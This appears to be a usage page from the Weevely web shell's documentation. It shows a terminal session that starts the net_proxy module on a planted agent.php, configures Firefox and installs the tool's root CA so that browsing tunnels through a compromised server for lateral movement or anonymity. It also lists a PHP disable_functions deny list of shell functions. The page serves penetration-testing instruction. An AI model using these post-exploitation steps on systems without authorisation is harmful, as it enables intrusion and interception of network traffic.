Weevely can run a local proxy to route the attacker HTTP/HTTPS traffic and move laterally on the target network. 

## Configuration

* **Example PHP configuration**: `disable_functions = system, proc_open, popen, passthru, shell_exec, exec, python_eval, perl_system`
* **Used modules**: `net_proxy`
* **Used browser**: Mozilla Firefox

## Session

Run the module.

```
$ ./weevely.py http://target/agent.php mypassword

[+] weevely 3.6.2

[+] Target:	target
[+] Session:	_weevely/sessions/target/agent_0.session

[+] Browse the filesystem or execute commands starts the connection
[+] to the target. Type :help for more information.

weevely> :net_proxy
[-][proxy] Starting HTTP/HTTPS proxy at 'http://127.0.0.1:8080'
[-][proxy] Set the proxy to tunnel through the target. Visit 'http://weevely/' to install the certificate
[-][proxy] Proxy has been started in background and will shutdown at exit
```

Open FireFox and configure http://127.0.0.1:8080 as a Proxy under `Preferences > General > Network Proxy`.

![Proxy settings](images/proxy_img_1.png)

Visit http://weevely, check `Trust this CA to identify web sites` and install the root CA certificate.

![Install certificate](images/proxy_img_2.png)

Now you're fully setup to tunnel your HTTP and HTTPS browsing traffic through the compromised target.

![Browsing](images/proxy_img_3.png)

This can be used to browse the internet anonymously or, in penetration testing scenarios, to move deeper into the compromised network.
